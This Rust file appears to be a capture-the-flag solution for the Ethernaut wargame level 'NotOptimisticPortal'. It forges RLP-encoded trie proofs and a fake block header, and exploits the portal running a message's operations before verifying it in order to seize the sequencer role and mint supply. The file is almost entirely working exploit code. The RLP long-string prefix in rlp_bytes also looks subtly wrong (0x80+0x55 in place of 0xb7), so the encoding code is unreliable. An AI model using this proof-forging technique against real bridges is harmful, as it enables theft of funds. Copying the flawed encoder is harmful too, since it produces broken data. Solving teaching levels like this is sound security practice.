//! Ethernaut 40 — NotOptimisticPortal.
//!
//! Goal: the portal's total supply must be above zero.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/NotOptimisticPortal.sol

use alloy::{
    primitives::address,
    primitives::{Address, B256, Bytes, U256, keccak256},
    sol_types::SolValue,
};
use async_trait::async_trait;
use ctf::ethereum::ethernaut::lvl40_not_optimistic_portal::*;
use ctf::{Actor, to_ether};

/// The L2 account the portal keeps message slots in.
const L2_TARGET: Address = address!("4242424242424242424242424242424242424242");

pub struct Exploit;

/// RLP of one byte string.
fn rlp_bytes(bytes: &[u8]) -> Vec<u8> {
    let length_prefix = |base: u8| -> Vec<u8> {
        let length = U256::from(bytes.len()).to_be_bytes::<32>();
        let first = length.iter().position(|byte| *byte != 0).unwrap_or(31);
        let mut out = vec![base + (32 - first) as u8];
        out.extend_from_slice(&length[first..]);
        out
    };
    match bytes.len() {
        1 if bytes[0] < 0x80 => bytes.to_vec(),
        len @ 0..=55 => {
            let mut out = vec![0x80 + len as u8];
            out.extend_from_slice(bytes);
            out
        }
        _ => [length_prefix(0x80 + 0x55), bytes.to_vec()].concat(),
    }
}

/// RLP of a list of pre-encoded items.
fn rlp_list(items: &[Vec<u8>]) -> Vec<u8> {
    let body: Vec<u8> = items.iter().flatten().copied().collect();
    let length = U256::from(body.len()).to_be_bytes::<32>();
    let first = length.iter().position(|byte| *byte != 0).unwrap_or(31);
    let mut out = match body.len() {
        len @ 0..=55 => vec![0xc0 + len as u8],
        _ => {
            let mut prefix = vec![0xf7u8 + (32 - first) as u8];
            prefix.extend_from_slice(&length[first..]);
            prefix
        }
    };
    out.extend_from_slice(&body);
    out
}

fn nibbles(key: &[u8]) -> Vec<u8> {
    key.iter().flat_map(|byte| [byte >> 4, byte & 0x0f]).collect()
}

/// The hex-prefix encoding of a key that ends a path (a leaf).
fn leaf_prefix(key: &[u8]) -> Vec<u8> {
    let nibbles = nibbles(key);
    let pairs = |slice: &[u8]| -> Vec<u8> {
        slice.chunks(2).map(|pair| pair[0] << 4 | pair[1]).collect()
    };
    if nibbles.len() % 2 == 1 {
        [vec![0x30 | nibbles[0]], pairs(&nibbles[1..])].concat()
    } else {
        [vec![0x20], pairs(&nibbles)].concat()
    }
}

/// A trie holding exactly one entry: its root and the one-node proof for it.
fn single_entry_trie(key: &[u8], value: &[u8]) -> (B256, Vec<u8>) {
    let node = rlp_list(&[rlp_bytes(&leaf_prefix(key)), rlp_bytes(value)]);
    (keccak256(&node), rlp_list(&[rlp_bytes(&node)]))
}

/// The slot of a message; the portal folds in every element but the last of
/// each array.
fn message_hash(
    receiver: &Address,
    amount: U256,
    receivers: &[Address],
    datas: &[Bytes],
    salt: U256,
) -> B256 {
    let mut receivers_hash = B256::ZERO;
    let mut datas_hash = B256::ZERO;
    if let Some(last) = receivers.len().checked_sub(1) {
        for index in 0..last {
            receivers_hash = keccak256(
                (receivers_hash, receivers[index]).abi_encode_params(),
            );
            datas_hash = keccak256(
                (datas_hash, datas[index].clone()).abi_encode_params(),
            );
        }
    }
    keccak256(
        (*receiver, amount, receivers_hash, datas_hash, salt).abi_encode(),
    )
}

/// A block header with the fields the portal reads: parent hash, state
/// root, number and timestamp.
fn block_header(
    parent_hash: B256,
    state_root: B256,
    number: U256,
    timestamp: U256,
) -> Vec<u8> {
    let empty_hash = keccak256([]);
    let number_field = |value: &U256| -> Vec<u8> {
        let bytes = value.to_be_bytes::<32>();
        let first = bytes.iter().position(|byte| *byte != 0).unwrap_or(31);
        rlp_bytes(&bytes[first..])
    };
    rlp_list(&[
        rlp_bytes(parent_hash.as_slice()),
        rlp_bytes(empty_hash.as_slice()),
        rlp_bytes(&[]),
        rlp_bytes(state_root.as_slice()),
        rlp_bytes(empty_hash.as_slice()),
        rlp_bytes(empty_hash.as_slice()),
        rlp_bytes(&[0u8; 256]),
        rlp_bytes(&[]),
        number_field(&number),
        rlp_bytes(&[]),
        rlp_bytes(&[]),
        number_field(&timestamp),
        rlp_bytes(&[]),
        rlp_bytes(&[0u8; 32]),
        rlp_bytes(&[0u8; 8]),
    ])
}

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let portal = NotOptimisticPortal::new(target.address, provider.clone());
        let parent_hash = portal.latestBlockHash().call().await?;
        let number = portal.latestBlockNumber().call().await?;
        let timestamp = portal.latestBlockTimestamp().call().await?;
        let me = offender.address();
        let amount = to_ether(1);

        // The portal runs a message's operations before it checks that the
        // message exists. The operations hand it the sequencer role and make
        // it submit a block whose state root is a trie of our making.
        let hand_over_sequencer = Bytes::copy_from_slice(
            &portal
                .updateSequencer_____76439298743(target.address)
                .calldata()
                .to_vec(),
        );
        let receivers = vec![target.address, target.address];

        // The slot ignores the last element of each array, so the block
        // header is not part of it.
        let slot = message_hash(
            &me,
            amount,
            &receivers,
            &[hand_over_sequencer.clone(), Bytes::new()],
            U256::ZERO,
        );
        let (storage_root, storage_proof) =
            single_entry_trie(slot.as_slice(), &[1]);
        let account = rlp_list(&[
            rlp_bytes(&[]),
            rlp_bytes(&[]),
            rlp_bytes(storage_root.as_slice()),
            rlp_bytes(keccak256([]).as_slice()),
        ]);
        let (state_root, state_proof) = single_entry_trie(
            keccak256(L2_TARGET.as_slice()).as_slice(),
            &account,
        );
        let header = block_header(
            parent_hash,
            state_root,
            number + U256::from(1u8),
            timestamp + U256::from(1u8),
        );
        let submit_block = Bytes::copy_from_slice(
            &portal
                .submitNewBlock_____37278985983(header.into())
                .calldata()
                .to_vec(),
        );

        portal
            .executeMessage(
                me,
                amount,
                receivers,
                vec![hand_over_sequencer, submit_block],
                U256::ZERO,
                NotOptimisticPortal::ProofData {
                    stateTrieProof: state_proof.into(),
                    storageTrieProof: storage_proof.into(),
                    accountStateRlp: account.into(),
                },
                1,
            )
            .from(me)
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
